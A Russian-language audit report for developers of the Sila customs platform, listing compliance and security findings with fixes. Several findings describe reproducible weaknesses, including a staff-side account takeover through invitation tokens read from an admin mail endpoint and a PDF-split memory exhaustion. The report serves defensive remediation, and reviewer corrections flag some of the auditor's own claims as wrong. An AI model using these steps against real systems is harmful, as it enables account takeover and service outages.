# Аудит 14.12.2026: что исправить, для разработчиков

Проверен коммит `7b759c04` (ветка `claude/happy-euler-oet404`). 50 находок: критично 1, высокая 5, средняя 20, низкая 24. Порядок: по серьёзности, затем ход поставки раньше столов, затем то, что открывает больше работы. Находки сгруппированы по функции, которую меняет исправление: если две находки правят одну функцию, они стоят рядом. Каждая ссылка `путь:строка` указывает на проверенный коммит.

Ваш отчёт о сделанном: заполненные столбцы `status` (сделано, частично, ждёт, не будет), `fixed_in` (коммит) и `note` в `REGISTER.csv`, а не отдельный документ. `BY-FILE.csv` показывает, какие находки касаются каждого файла.

Воспроизведения лежат в `repro/` вне всех наборов: запуск одного файла, например `cd server && npx vitest run ../docs/build/audit/2026-12-14/repro/FD/road-owner-fca.test.ts`. Стражи предложены в карточках и в наборы не вписаны.

Три карточки влиты в другие: FD-07 в PS-04, PS-03 в SR-06, SR-15 в FD-13.

## `server/src/config.ts` · `loadConfig`

### 1. SR-01 (критично): Персональные данные участников из России на sila-ru хранятся в песочнице во Франкфурте, а политика конфиденциальности говорит, что они в России и что в песочнице нет реальных данных

- **Открывает снова:** A6-02, В-37, В-39 (решение владельца 8.12: «песочнице пока можно не указывать»); ADR 0017
- **Где:** сервер: не на экране (развёртывание sila-ru); текст политики — /privacy
- **Что не так:** (1) Задание аудита: «sila-ru runs real brokers' and the customs specialist's files». (2) sila-ru развёрнут как песочница. В коммите `c5b7f304` сказано: «песочнице (SANDBOX=on) их пока можно не указывать… выкладка dep-dcc8okgm7kps73el5um0 на sila-ru». Шаблон `render.yaml` задаёт `region: frankfurt` и `SANDBOX` on. По `CLAUDE.local.md` база в Neon, eu-central-1. (3) `server/.env.example:150-151`: «SANDBOX… on for a deployment holding test data only… Never on where real companies work». (4) `web/src/lib/legal.ts:127` говорит участникам: «The personal data of participants in Russia is recorded, stored and processed on servers in Russia and is not passed to services abroad: e-mail goes through a mail server in Russia». `legal.ts:105`: «In the test sandbox only (it holds no real company's data), Sila sends its e-mail… through the Gmail API». (5) Код это допускает: `config.ts:285` снимает требование `HOST_COUNTRY` для песочницы, `config.ts:289` разрешает в песочнице почту через Gmail и Brevo. При старте сервер сам пишет в журнал: «sandbox: Sila's admins can open any seat and read every e-mail sent (test data only, ADR 0017)». На стенде SR сервер пишет эту строку при каждом старте.
- **Правило:** `server/src/config.ts:280-290` `loadConfig`: проверка production считает песочницу развёртыванием без требований к стране и почте. Признака, что в песочнице нет реальных участников, нет. Ни одно правило не сравнивает режим с тем, что обещает `legal.ts`.
- **Код (все места):** `server/src/config.ts:285`, `server/src/config.ts:289`, `web/src/lib/legal.ts:127`, `web/src/lib/legal.ts:105`
- **Функции:** loadConfig
- **Те же файлы правят:** SR-07, PS-06, SR-17
- **Исправление:** Решение владельца о sila-ru: перенести реальных участников на стенд в России или отключить `SANDBOX`. В коде: `config.ts:285` вернуть требование `HOST_COUNTRY`/`RU_PROXY` для любого `NODE_ENV=production`, а для песочницы требовать явного признания `SANDBOX_TEST_DATA_ONLY=yes`. Тогда стенд не может молча стать рабочим.
- **Страж:** `server/test/config.test.ts`: для каждого сочетания `SANDBOX`×`MAIL_TRANSPORT`×`HOST_COUNTRY` production без страны России или с почтой за рубежом не стартует, если песочница не объявлена «только тестовые данные».
- **Воспроизведение:** Чтение `render.yaml`, `server/.env.example:150-152`, `config.ts:280-290`, `legal.ts:105,127`, коммит `c5b7f304`; `GET https://sila-ru.onrender.com/api/health` (сервер отвечает, т. е. это не статичный сайт); на стенде SR сервер с `SANDBOX=on` пишет предупреждение при старте. Настройки sila-ru не читались (запрет)
- **Готово, когда:** `GET /api/health` sila-ru или новая строка в `/api/ops` называет страну размещения RU и `sandbox:false`; `node -e` с `NODE_ENV=production SANDBOX=on` без `HOST_COUNTRY` и без признания «только тестовые данные» → `loadConfig` бросает ошибку
- **Основание:** 152-ФЗ ст. 18 ч. 5 (ред. действующая; pravo.gov.ru, официальная копия в библиотеке не перечитывалась 14.12, проверит VF); КоАП РФ ст. 13.11 ч. 8; ADR 0017; решение владельца 8.12 (коммит `a4788459`)
- **Внесено:** `a4788459`, 08.12.2026, «A sandbox may leave where it runs and its storage limit out for now»; текст политики — `94e2d423`, 08.12.2026
- **Поправка проверяющего (обязательна):** (1) Убрать ссылку на CLAUDE.local.md (это локальные заметки о другом проекте, не доказательство репозитория). (2) Довод заменён проверяемым: sila-ru отвечает на хосте onrender.com, то есть работает на Render, а у Render нет региона в России (Oregon, Ohio, Virginia, Frankfurt, Singapore); render.yaml называет базу «the Neon connection string», а у Neon нет региона в России. Вывод «данные за рубежом» — проверено, без чтения настроек Render. (3) «Внесено» дополнить: 5b0a00ef (08.12) — почта через Gmail/Brevo в песочнице. (4) Исправление: не объявление SANDBOX_TEST_DATA_ONLY, а правило, которое держится само: песочница принимает только зарезервированные адреса (reservedEmail уже есть) — тогда в ней физически не может оказаться реальная компания.
- **Размер:** L; ждёт: решение владельца о размещении sila-ru (вопрос 1)

### 2. SR-17 (низкая): Описание настройки EBL противоречит её значению по умолчанию

- **Открывает снова:** QA CF-06 (`ae052f6f`)
- **Где:** `server/.env.example:153-155`
- **Что не так:** `.env.example:153`: «eBLs issued… off (the default) until Russian law gives an eBL kept in Sila a basis (КТМ РФ ст. 117)». `config.ts:173`: `EBL: z.enum(["off","on"]).default("on")`.
- **Правило:** `server/src/config.ts:173` изменён в `c87f5c45` (решение владельца 7.12), `.env.example` нет
- **Код (все места):** `server/src/config.ts:173`
- **Те же файлы правят:** SR-01, PS-06
- **Исправление:** `server/.env.example:153-155`: текст и `EBL=on`
- **Страж:** `A6-09.test.ts` расширить: значение в `.env.example` равно `default()` в `config.ts` для каждой настройки, где комментарий говорит «(the default)»
- **Воспроизведение:** Сравнение `.env.example` и `config.ts` скриптом по всем 89 настройкам (`FUNCTIONS-SR.csv`)
- **Готово, когда:** Текст и значение совпадают
- **Основание:** Решение владельца 7.12 (`c87f5c45`)
- **Внесено:** `c87f5c45`, 07.12.2026, «eBLs issued in Sila on: Sila's own record of the bill between the file's parties (the owner, 7 December)»
- **Размер:** S

## `web/src/lib/sila/engine.ts` · `ownerOf`

### 3. FD-01 (высокая): Автоперевозка на FCA без экспедитора: документы перевозчика (договор перевозки и вся цепочка, документы на тягач и прицеп, доверенность на передачу груза) запрашиваются у поставщика, а не у импортера, который заключил перевозку

- **Где:** Импортер → досье (авто, FCA, экспедитор не назван) → «Документы»; поставщик → его ссылка/стол → «Ваши документы»
- **Что не так:** Проба `repro/FD/road-owner-fca.test.ts`: импортер «Горизонт Трейд» открывает автодосье на пост «lvovsky» (внутренний), поставщик ningbo, экспедитора нет, отмечает перецепку. Строки `M-VEHDOC-TRANSIT`, `M-HANDOVER-CHAIN`, `M-HANDOVER-POA`, `M-HANDOVER-VEHDOC`: на EXW владелец `gorizont` (верно), на CPT и DAP `ningbo` (верно), на **FCA `ningbo`** (неверно: должен быть `gorizont`). Так же на FCA поставщику уходят `M-FWDCONTRACT`, `M-CARRCONTRACT`, `M-TIRAPPR`, `M-TIR` (та же ветка).
- **Правило:** `web/src/lib/sila/engine.ts:232 ownerOf`, ветка `owner === "forwarder"`: `s.forwarder ?? (incotermOf(...).rule === "EXW" ? s.importer : s.exporter)`. Ветка различает только EXW, а не того, кто заключает перевозку (`sellerCarries`, `incoterms.ts:35`). Все строки дорожной перевозки в `catalog.ts:850–896` имеют владельца `"forwarder"`, поэтому ошибка во всех них на FCA (и на FAS/FOB, если такие строки появятся для моря). Тот же факт («кто заключает перевозку») уже считается иначе в трёх местах: `actions.ts:3148` и `actions.ts:8932` (`sellerCarries`), `workflow/acts.ts:457` (роль «booking»). Это нарушение правила «один факт — одна функция».
- **Код (все места):** `web/src/lib/sila/engine.ts:232`, `web/src/lib/sila/catalog.ts:854`, `web/src/lib/sila/catalog.ts:861`, `web/src/lib/sila/catalog.ts:865`, `web/src/lib/sila/catalog.ts:869`, `web/src/lib/sila/catalog.ts:875`, `web/src/lib/sila/catalog.ts:879`, `web/src/lib/sila/catalog.ts:887`, `web/src/lib/sila/catalog.ts:890`, `web/src/lib/sila/catalog.ts:893`, `web/src/lib/sila/incoterms.ts:35`, `web/src/lib/sila/workflow/acts.ts:457`, `web/src/lib/sila/actions.ts:3148`, `web/src/lib/sila/actions.ts:8932`
- **Функции:** ownerOf, M, sellerCarries
- **Те же файлы правят:** RL-02, RL-04, FD-02, PS-02, FD-05, FD-03, SR-05, FD-08, FD-11, FD-14
- **Исправление:** В `engine.ts ownerOf` ввести владельца `"carriage"`: `s.forwarder ?? (sellerCarries(s.incoterm) ? s.exporter : s.importer)`; перевести на него в `catalog.ts` строки `M-VEHDOC`, `M-VEHDOC-TRANSIT`, `M-TIR`, `M-TIRAPPR`, `M-FWDCONTRACT`, `M-CARRCONTRACT`, `M-HANDOVER-CHAIN`, `M-HANDOVER-POA`, `M-HANDOVER-VEHDOC` (и такие же строки ж/д, авиа и моря, где они есть). `workflow/acts.ts:457` «booking» и `actions.ts:3148`, `8932` читать ту же функцию (например, `carriageContractor(s)` в `incoterms.ts`).
- **Страж:** `server/test/road-carriage.test.ts`: для каждого из 11 правил Инкотермс и каждой строки с владельцем `"carriage"` владелец без экспедитора равен `sellerCarries(term) ? exporter : importer`, а с экспедитором — экспедитору.
- **Воспроизведение:** Стенд ядра на `seed()`; `cd server && npx vitest run --dir ../docs/build/audit/2026-12-14/repro/FD road-owner-fca`: EXW, CPT, DAP проходят, FCA падает (все четыре строки `ningbo`). Проба всех условий: `repro/FD/probe-road.test.ts`.
- **Готово, когда:** `repro/FD/road-owner-fca.test.ts`: до исправления 1 из 4 падает (FCA), после все 4 проходят; страж в `road-carriage.test.ts` проходит на всех 11 условиях
- **Основание:** Инкотермс 2020 (ICC, публикация № 723), FCA A4 «The seller has no obligation to the buyer to make a contract of carriage», B4 «The buyer must contract or arrange at its own cost for the carriage of the goods from the named place of delivery»; комментарий ICC «Under all F terms the buyer has the obligation to contract for carriage». Источник: https://library.iccwbo.org/content/tfb/BOOKS/BK_0049/BK_0049_04_RulesAny.htm, прочитано 14.12.2026, издание ICC (официальное). ТК ЕАЭС ст. 89 п. 1 подп. 1 — по цитате правила в `catalog.ts`, у источника проверяет RL.
- **Внесено:** `ownerOf`: с начала истории клона (`63f140df`, 18.11.2026). Строки `M-VEHDOC-TRANSIT`, `M-FWDCONTRACT`, `M-CARRCONTRACT`, `M-HANDOVER-*`: `7b759c04` (14.12.2026, «Road transit review (TR-01..TR-04)…»), которые и сделали ошибку видимой на перецепке и внутреннем посте
- **Размер:** M

## `web/src/lib/sila/filing.ts` · `box44`

### 4. RL-01 (высокая): Брокер получает лист ДТ на компонент товара, ввозимого частями по решению о классификации, без признака в графе 7, без нумерации в графе 31 и без решения и уведомления в графе 44

- **Открывает снова:** TR-03 (обзор 14.12, NEXT-STEPS)
- **Где:** брокер → досье (автомобиль, внутренний пост, «товар частями: несколько партий») → Декларация → лист ДТ; тот же лист в PDF (`server/src/pdf/filing.ts`)
- **Что не так:** Проба `repro/RL/RL-01.probe.test.ts`: досье на Львовский пост, решение 10013000/150926/КР-0042 (код 8414510000), уведомление УВ-1, инвойс INV-A с двумя строками (рама пресса, гидроагрегат). Что даёт Sila: (1) Графы 7 на листе нет: нет строки «ОКТ»/«ЗПК»/«ПКТ». (2) В графе 44 одна строка «04021/1 INV-A ОТ 01.10.2026»: нет решения (код 05012), уведомления (05031) и изменяющего решения (05014). (3) Позиция одна, «Рама пресса, Гидроагрегат» под 8414510000, без нумерации компонентов «1 / 1.1». (4) Нет итогов по последнему компоненту и номеров прежних ДТ в графе 40. (5) Компоненты и обычные товары одного отправителя попадают в одну ДТ: `consignments` делит только по отправителю.
- **Правило:** Лист и графа 44 строятся без учёта `s.parts`. В `DOC_KIND_CODE` (`filing.ts:281`) нет `CLASSDEC`, `PLANNOTICE` и `BOM`, а в `CUSTOMS_USES` (`gov.ts:37`) их тоже нет, поэтому `filingDocs` их отбрасывает. `sheetRowsAt` не строит графу 7. `declItems` не знает о компонентах. Ошибка не в одном примере, а в каждом досье с `parts: "several"` в любом виде транспорта.
- **Код (все места):** `web/src/lib/sila/filing.ts:314`, `web/src/lib/sila/filing.ts:281`, `web/src/lib/sila/gov.ts:37`, `web/src/lib/sila/filing.ts:820`, `web/src/lib/sila/filing.ts:385`, `web/src/lib/sila/filing.ts:641`, `web/src/lib/sila/filing.ts:345`, `server/src/pdf/filing.ts`
- **Функции:** box44, DOC_KIND_CODE, CUSTOMS_USES, filingDocs, sheetRowsAt, declItems, consignments
- **Те же файлы правят:** RL-05
- **Исправление:** `filing.ts:281` `DOC_KIND_CODE`: добавить `CLASSDEC: "05012"`, `PLANNOTICE: "05031"` (и код изменяющего решения 05014, когда такой тип появится). `gov.ts:37` `CUSTOMS_USES`: добавить `CLASSDEC`, `PLANNOTICE`, `BOM`. `filing.ts:385` `sheetRowsAt`: при `inParts(s)` строка графы 7 по одной функции факта «вид ДТ компонента» (первый/промежуточный/последний; последний отмечает декларант). `filing.ts:641` `declItems`: при `parts` одна позиция «1» на код решения и подпозиции по строкам инвойса. `filing.ts:345` `consignments`: делить ещё по «компонент / не компонент».
- **Страж:** Одна проверка в `server/test/filing.test.ts` для всех видов транспорта и всех постов из `catalog.ts` POSTS: в досье с `parts: "several"` и решением лист содержит графу 7 из множества {ОКТ, ЗПК, ПКТ, ППК}, а `box44` содержит номер решения с кодом 05012 и номер уведомления с кодом 05031. Плюс проверка, что каждый тип документа из `CUSTOMS_USES` имеет код в `DOC_KIND_CODE` или стоит в `NOT_IN_BOX44` (`filing.ts:267`) с причиной.
- **Воспроизведение:** Ядро, без стенда: `cd server && npx vitest run --dir <repo>/docs/build/audit/2026-12-14/repro/RL RL-01` (сейчас 2 красных теста). Проба `RL-01.probe` печатает лист, графу 44 и позиции (досье SF-26-0422 в памяти, из `seed.ts`).
- **Готово, когда:** `repro/RL/RL-01.test.ts`: оба теста сейчас красные, после исправления зелёные; страж в `filing.test.ts` проходит
- **Основание:** ТК ЕАЭС ст. 117 п. 1–3 и 8, ст. 111 п. 5 пп. 4: официальная копия библиотеки (`eaeu-customs-code.json`, docs.eaeunion.org, текст 2017 г.); consultant.ru (неофициально), прочитано 14.12.2026. 289-ФЗ ст. 16, ст. 103: официальная копия библиотеки (редакция 04.08.2026). Порядок заполнения ДТ, Решение КТС № 257, разд. X.2 п. 41.5–41.8, действующая редакция (sudact.ru и consultant.ru, редакция 20.10.2026, неофициально, прочитано 14.12.2026). Подтверждено официальным письмом ФТС: sztu.customs.gov.ru/document/text/531148 (опубликовано 15.12.2023, официально, прочитано 14.12.2026) и методические рекомендации ФТС customs.gov.ru/folder/6827/document/342651 (01.06.2022, официально, прочитано 14.12.2026). Коды 05012, 05014, 05031: Решение КТС № 378, прил. 8 (consultant.ru, редакция 21.09.2026, неофициально, прочитано 14.12.2026). Коды ОКТ, ЗПК, ПКТ, ППК: Решение КТС № 378, прил. 6 (там же).
- **Внесено:** `7b759c04`, 14.12.2026, «Road transit review (TR-01..TR-04): carrier's documents, change of truck, goods in parts, summary specification»: ввёл типы `CLASSDEC`/`PLANNOTICE`/`BOM` и правила `B-PARTS-*`, но не донёс их до листа ДТ
- **Размер:** M

## `server/src/routes/api.ts` · `splitPdf`, `admin`

### 5. SR-03 (высокая): Один запрос разрезки PDF от любого места или держателя ссылки поднимает память сервера на гигабайт, три запроса — на 2,2 ГБ

- **Открывает снова:** A6-01 (исправлено для базы, не для памяти)
- **Где:** отправитель → досье → загрузка → «Разделить» (`POST /api/blobs/split`)
- **Что не так:** `repro/SR/split-pdf.mjs` делает PDF 21,9 МБ: 30 страниц, одно изображение на всех. `repro/SR/split-memory.mjs` на свежем сервере, место a.orlov. Загрузка 201. Разрезка на 30 частей → 201: хранится 656 131 972 байт, RSS сервера 387 → **1 283 МБ**. Три таких запроса одновременно → RSS **2 610 МБ**. Один из трёх запросов получил 429 `upload_budget`, но только после того, как его части уже собраны в памяти. В шаблоне `render.yaml:11` стоит `plan: free`, а у бесплатного плана Render 512 МБ памяти.
- **Правило:** `server/src/routes/api.ts:492-505` маршрут `/api/blobs/split`. Он не берёт место в `held`/`HELD_MAX`, как загрузка (`api.ts:414`) и склейка страниц (`api.ts:461`). `server/src/pdf/kit.ts:280 splitPdf` строит все части сразу (`Promise.all`), а `keepWithinBudget` (`blobs.ts:140`) и `storageFull` проверяют размер уже после.
- **Код (все места):** `server/src/routes/api.ts:492`, `server/src/pdf/kit.ts:280`, `server/src/core/blobs.ts:140`, `server/src/routes/api.ts:414`, `server/src/routes/api.ts:461`
- **Функции:** splitPdf, keepWithinBudget
- **Те же файлы правят:** SR-06, FD-12, SR-16
- **Исправление:** `api.ts:492`: занять место в `held` на оценку (`src.bytes.length × parts.length` или точную по объектам) до `splitPdf`, отказать 503 `busy` и 413 `too_large`, освободить в `finally`. `kit.ts:280 splitPdf`: собирать части последовательно и прекращать, если сумма превысила `MAX_UPLOAD × 2`. Каждая часть не больше `MAX_UPLOAD`.
- **Страж:** `server/test/uploads-memory.test.ts`: для upload, pages и split один и тот же PDF с общим объектом на всех страницах даёт ответ не 201, если выход больше `MAX_UPLOAD` на файл. Учёт `held` у трёх маршрутов один (одна функция)
- **Воспроизведение:** Стенд SR, `repro/SR/split-pdf.mjs`, `repro/SR/split-memory.mjs`: «split 30 parts: 201 30 parts, 656131972 bytes kept 12242 ms, peak RSS 1283 MB / 3 at once: 201 201 429 25902 ms, peak RSS 2610 MB»
- **Готово, когда:** `repro/SR/split-memory.mjs` с `big.pdf`: разрезка получает 413/422, пик RSS не выше исходного больше чем на 100 МБ
- **Основание:** `research/22_FUNCTIONAL_SPEC.md` (25 МБ на файл); `api.ts:49-51` `MAX_UPLOAD`, `HELD_MAX`; решение по A6-01
- **Внесено:** `b90c3bc6`, 06.12.2026, «QA RD-08: a combined PDF is proposed as its documents by their titles and split on the sender's confirmation»
- **Размер:** M

### 6. SR-06 (средняя): Маршруты администратора Sila проверяют только рабочее место, а не правило из `policy.ts`, и кнопка «Удалить учётную запись» не читает правила

- **Где:** Sila → «Организации» → люди компании → «Удалить учётную запись»; `POST /api/admin/companies/remove`, `/api/admin/people/delete`, `/api/admin/partners/restore`; `GET /api/admin/billing`
- **Что не так:** Маршруты пускают любого человека рабочего места `admin`. На стенде S-37 (i.tarasov, не администратор) читает `/api/admin/billing` (200: все счета, пополнения и плата всех компаний), хотя окно «Финансы» от него скрыто. Удаление компании навсегда и удаление учётной записи стоят на той же проверке. Кнопка «Удалить учётную запись» (`admin/organisations/page.tsx:239`) показывается любому, кто открыл окно, и не читает правила.
- **Правило:** `server/src/routes/api.ts:141` и `:160` (`w.viewer.ws !== "admin"`), `api.ts:175`; `server/src/routes/ops.ts:45 admin()` для всех чтений администратора. Это проверки вне `policy.ts`. Правил `canDeleteAccount` и `canRemoveCompaniesForGood` нет.
- **Код (все места):** `server/src/routes/api.ts:139`, `server/src/routes/api.ts:158`, `server/src/routes/api.ts:173`, `server/src/routes/ops.ts:45`, `web/src/app/admin/organisations/page.tsx:239`
- **Функции:** admin
- **Те же файлы правят:** SR-03, SR-02, FD-12, SR-16
- **Исправление:** `policy.ts`: добавить `canEraseForGood(st,a)` = оператор + `isAdmin` и `canSeeFinances` = `canManageFinances`. `api.ts:141,160,175` и `ops.ts:82` (billing) проверяют их через состояние вызывающего. `admin/organisations/page.tsx:239`: показывать кнопку по `canEraseForGood`.
- **Страж:** `server/test/admin-routes.test.ts`: для каждого маршрута `/api/admin/*` и сотрудника Sila без `admin` ответ 403, кроме чтений, которые правило ему разрешает. Список маршрутов берётся из `app.printRoutes()`, а не вручную
- **Воспроизведение:** `seat-commands.csv`: S-37 `read:admin-billing` 200, `read:admin-mail` 200, `read:ops` 200. Маршруты удаления прочитаны в коде, на стенде не вызывались (необратимы)
- **Готово, когда:** `grid.ts S-37`: `read:admin-billing` → 403; `curl -X POST /api/admin/people/delete` от S-37 → 403; от S-38 → как сейчас
- **Основание:** CLAUDE.md, Working rules («Every action… checks who may take it in policy.ts, and its button reads the same rule»); `research/22_FUNCTIONAL_SPEC.md:174`
- **Внесено:** `63f140df`, 18.11.2026 (маршруты); `c49032ca`, 08.12.2026, «Финансы: the fee switched on by Sila's administrator…» (журнал оплат за той же проверкой рабочего места)
- **Поправка проверяющего (обязательна):** Остаётся; в него влит PS-03.
- **Размер:** S

### 7. SR-16 (низкая): Ответ здоровья даёт только идентификатор сборки экранов

- **Где:** `GET /api/health`
- **Что не так:** sila-ru отвечает `{"ok":true,"web":"<идентификатор>"}`. `web` — идентификатор сборки Next, и с коммитом его не сопоставить.
- **Правило:** `server/src/routes/api.ts:118` маршрут `/api/health`
- **Код (все места):** `server/src/routes/api.ts:118`
- **Те же файлы правят:** SR-03, SR-06, FD-12
- **Исправление:** `Dockerfile`: `ARG SOURCE_COMMIT` → `ENV`; `api.ts:121`: `commit: process.env.SOURCE_COMMIT?.slice(0, 8)`.
- **Страж:** Не нужен
- **Воспроизведение:** `curl https://sila-ru.onrender.com/api/health` (один раз)
- **Готово, когда:** `/api/health` возвращает `commit`
- **Основание:** Задание аудита §2
- **Внесено:** `63f140df`, 18.11.2026
- **Размер:** S

## `server/src/routes/ops.ts` · `admin`

### 8. SR-02 (высокая): Сотрудник Sila без прав администратора берёт ссылку приглашения из чужого письма, задаёт пароль и входит как приглашённый

- **Открывает снова:** ADR 0017 («Superseded… the mail reader… removed»)
- **Где:** Sila (сотрудник) → `GET /api/admin/mail/recent` (окно почты в «Связи» администратора)
- **Что не так:** `repro/SR/mail-takeover.mjs` на стенде SR (`SANDBOX=on`, как sila-ru). Вход `i.tarasov@sila.ru` (S-37, сотрудник Sila, не администратор). `GET /api/admin/mail/recent?to=sr.pending@example.com` → 200, текст письма со ссылкой `…/accept/?token=…`. Затем без входа `POST /api/auth/invite/accept {token, password}` → 200. Вход как `sr.pending@example.com` с паролем, который выбрал сотрудник, → удался, место `p-hamr3e61fx5e232w`.
- **Правило:** `server/src/routes/ops.ts:107-121` (маршрут `/api/admin/mail/recent`): в песочнице отдаёт `text` каждого письма, служебные (`kind='account'`) тоже. `server/src/mail/outbox.ts:217 drainOutbox` в песочнице хранит ссылки в отправленных письмах (`keepLinks`). `ops.ts:45 admin()` пропускает любого человека рабочего места `admin`.
- **Код (все места):** `server/src/routes/ops.ts:107`, `server/src/routes/ops.ts:45`, `server/src/mail/outbox.ts:217`, `server/src/routes/auth.ts:515`
- **Функции:** admin, drainOutbox
- **Те же файлы правят:** SR-06, FD-12
- **Исправление:** `ops.ts:121`: не отдавать `text` для `kind='account'` и вырезать ссылки и коды (`[link]`, `[code]`) из текста любого письма. `outbox.ts:217`: `keepLinks` только при `TEST_ROUTES`, не при `SANDBOX`.
- **Страж:** `server/test/admin-mail.test.ts`: для каждого шаблона из `templates.ts` письмо в песочнице, прочитанное через `/api/admin/mail/recent`, не содержит ни одного токена из таблицы `auth_tokens` и ни одного кода подписи
- **Воспроизведение:** Стенд SR, `repro/SR/mail-takeover.mjs`, вывод: `mail/recent as a Sila member: 200 1 e-mails` / `invite/accept…: 200` / `signed in as sr.pending@example.com…: yes`
- **Готово, когда:** `repro/SR/mail-takeover.mjs` печатает `an invitation link in the text: no` и завершается с кодом 1
- **Основание:** ADR 0017 (отмена чтения почты); `SECURITY.md` («a bank… signs with a code Sila e-mails to the bank's own address… so holding the link isn't enough»)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation» (маршрут и `keepLinks`)
- **Размер:** S

## `.github/workflows/ci.yml`

### 9. SR-04 (высокая): Каждый коммит рабочей ветки без «[skip render]» сам уходит на sila-ru, проверка CI не нужна

- **Где:** система выпуска
- **Что не так:** (1) sila-ru строится с рабочей ветки и выкладывается автоматически. NEXT-STEPS §1: «Live on the branch's latest commit». Коммиты, которые не должны уйти, помечены «[skip render]». (2) У `7b759c04` нет этой метки: в `server/` и `web/` изменены 23 файла (+609 −36 строк), прогона выпуска нет. По заданию аудита именно он работает на sila-ru. Последний прошедший прогон — 17 на `8dccf039`. С `8dccf039` до `7b759c04` в `server`, `web`, `infra` и `scripts` изменены 42 файла (+1 045 −67), в том числе в `33310d6c` и `7052d0f3`. `deploy.mjs` отказал бы этому коммиту. (3) `a4788459` (изменил `server/src/config.ts`, помечен «[skip render]») выложен 8.12 через API Render (`dep-dcc8okgm7kps73el5um0`, коммит `c5b7f304`), а прогон 15 прошёл на `fe20f1ca`. (4) Ничто не требует запускать `deploy.mjs`. Ключ Render позволяет выложить любой коммит.
- **Правило:** Ворота держатся только на скрипте `scripts/deploy.mjs:51-61`, который вызывается вручную. Автовыкладка Render по ветке и ручные вызовы API его обходят. Чтобы не выложить, нужна метка в сообщении коммита: защита наоборот.
- **Код (все места):** `.github/workflows/ci.yml:9`, `scripts/deploy.mjs:51`, `docs/NEXT-STEPS.md:12`
- **Те же файлы правят:** SR-09, SR-10
- **Исправление:** Выключить автовыкладку sila-ru (`autoDeploy: false`, как в `render.yaml`). Выкладывать только задачей GitHub Actions, которая запускается по `workflow_run` успешного прогона выпуска и вызывает `deploy.mjs` с ключом из секретов репозитория. Или Render Deploy Hook, который знает только эта задача. Заголовок `ci.yml` и README говорят то, что держится.
- **Страж:** `scripts/check-deploy.mjs` в задании `server`: `render.yaml` и настройки сервиса в репозитории (описание) имеют `autoDeploy: false`; в `ci.yml` есть задача выкладки, зависящая от всех заданий выпуска
- **Воспроизведение:** `gh api repos/sila-trade/Silatraderussia/actions/runs`: прогоны 1–17. `git log 8dccf039..7b759c04`. Коммит `c5b7f304`. NEXT-STEPS §1. Настройки сервиса sila-ru не читались (запрет)
- **Готово, когда:** Пустой коммит с изменением `server/src` без прогона выпуска не меняет `web` в `GET https://sila-ru.onrender.com/api/health` (или новое поле `commit`, SR-16); выкладка идёт только из задачи CI
- **Основание:** `.github/workflows/ci.yml:9-10`; `scripts/deploy.mjs:1-5`; CLAUDE.md (полный набор в прогоне выпуска CI)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation» (заголовок ci.yml и deploy.mjs); автовыкладка sila-ru настроена вне репозитория
- **Поправка проверяющего (обязательна):** Пункт (2) неверен: у 7b759c04 метка «[skip render]» есть (12-я строка сообщения), как у всех 7 коммитов 8dccf039..7b759c04. Render пропускает автовыкладку по метке в любом месте сообщения, поэтому 7b759c04, если он работает на sila-ru, выложен вручную (API или панель), как a4788459 (c5b7f304). Пункт (1) не доказан: строка NEXT-STEPS «Live on the branch's latest commit» описывает прежний статичный сайт. Правило под этим остаётся: ворота — только ручной скрипт deploy.mjs, а ключ Render выкладывает любой коммит. Исправление: выкладка только задачей CI после успешного прогона выпуска (хук или ключ — только в секретах CI); метка [skip render] воротами не считается. Страж: в репозитории нет другого пути выкладки, кроме этой задачи.
- **Размер:** S; ждёт: согласие владельца на изменение настройки Render (вопрос 2)

## `web/src/lib/sila/road.ts` · `partsCheck`, `CHECK`, `partyKey`

### 10. RL-02 (средняя): Sila ставит «пройдено», хотя решение могло быть выдано другому лицу или для другого таможенного органа, а компоненты идут разным получателям

- **Открывает снова:** TR-03
- **Где:** импортер или брокер → досье → Проверки → «Компоненты ввозятся по решению о классификации»; стол таможни
- **Что не так:** `partsCheck` проверяет только код решения (есть ли он в списке 289-ФЗ ст. 392 ч. 3), строки инвойса не под другим кодом, срок решения против прибытия и номер решения в спецификации и уведомлении. Условия (2)–(4) не проверяются. Их нельзя проверить, потому что форма `CLASSDEC` (`doc-fields.ts:185`) содержит только `itemCode` и `validUntil`: нет полей «кому выдано» (ИНН/ОГРН заявителя) и «таможенный орган декларирования». В пробе `RL-01.probe` состояние «pass». Срок подачи ДТ на последний компонент (п. 8, не позднее двух лет с первой ДТ серии) тоже не ведётся: досье серии между собой не связаны.
- **Правило:** `web/src/lib/sila/road.ts:81 partsCheck`: условие «пройдено» при любом заявителе и любом посте. Это касается каждого досье с `parts: "several"`, в любом виде транспорта.
- **Код (все места):** `web/src/lib/sila/road.ts:81`, `web/src/lib/sila/doc-fields.ts:185`, `web/src/lib/sila/engine.ts:2406`, `web/src/components/sila/checks.tsx:103`
- **Функции:** partsCheck
- **Те же файлы правят:** FD-01, RL-04, FD-02, PS-02, FD-08
- **Исправление:** `web/src/lib/sila/doc-fields.ts:185`: для `CLASSDEC` добавить `holderInn` и `customsBody` (чтение и подтверждение отправителем, как у других полей). `web/src/lib/sila/road.ts:81 partsCheck`: три сверки выше, через существующие функции фактов (декларант, получатель, пост досье). Новые сообщения в `msg-catalogue.ts` (`check.parts.holder`, `check.parts.body`, `check.parts.consignee`).
- **Страж:** Не нужен: тест `partsCheck` (`server/test/road-carriage.test.ts`, TR-03) получает три новых исхода, и правило само себя доказывает.
- **Воспроизведение:** Чтение `road.ts:81–101` и `doc-fields.ts:185–186`; проба `repro/RL/RL-01.probe.test.ts` (partsCheck «pass»)
- **Готово, когда:** Тест `partsCheck` с решением на другой ИНН даёт «fail»; с решением без заявителя даёт «warn»; с совпадающими — «pass»
- **Основание:** ТК ЕАЭС ст. 117 п. 3 и п. 8: официальная копия библиотеки (docs.eaeunion.org, текст 2017 г.); consultant.ru и garant.ru (неофициально), прочитано 14.12.2026. 289-ФЗ ст. 16: официальная копия библиотеки (редакция 04.08.2026). Форма решения: Приказ ФТС № 194 от 06.02.2019, по методическим рекомендациям ФТС customs.gov.ru/folder/6827/document/342651 (официально, прочитано 14.12.2026); графы 2 и 3 формы (орган декларирования, заявитель) по law.tks.ru/document/24797 (форма 2015 г., неофициально).
- **Внесено:** `7b759c04`, 14.12.2026, «Road transit review (TR-01..TR-04)…»
- **Размер:** M

### 11. RL-04 (средняя): Две новые проверки автоперевозки не говорят, на какой норме стоят, а страж L1-13 их не видит

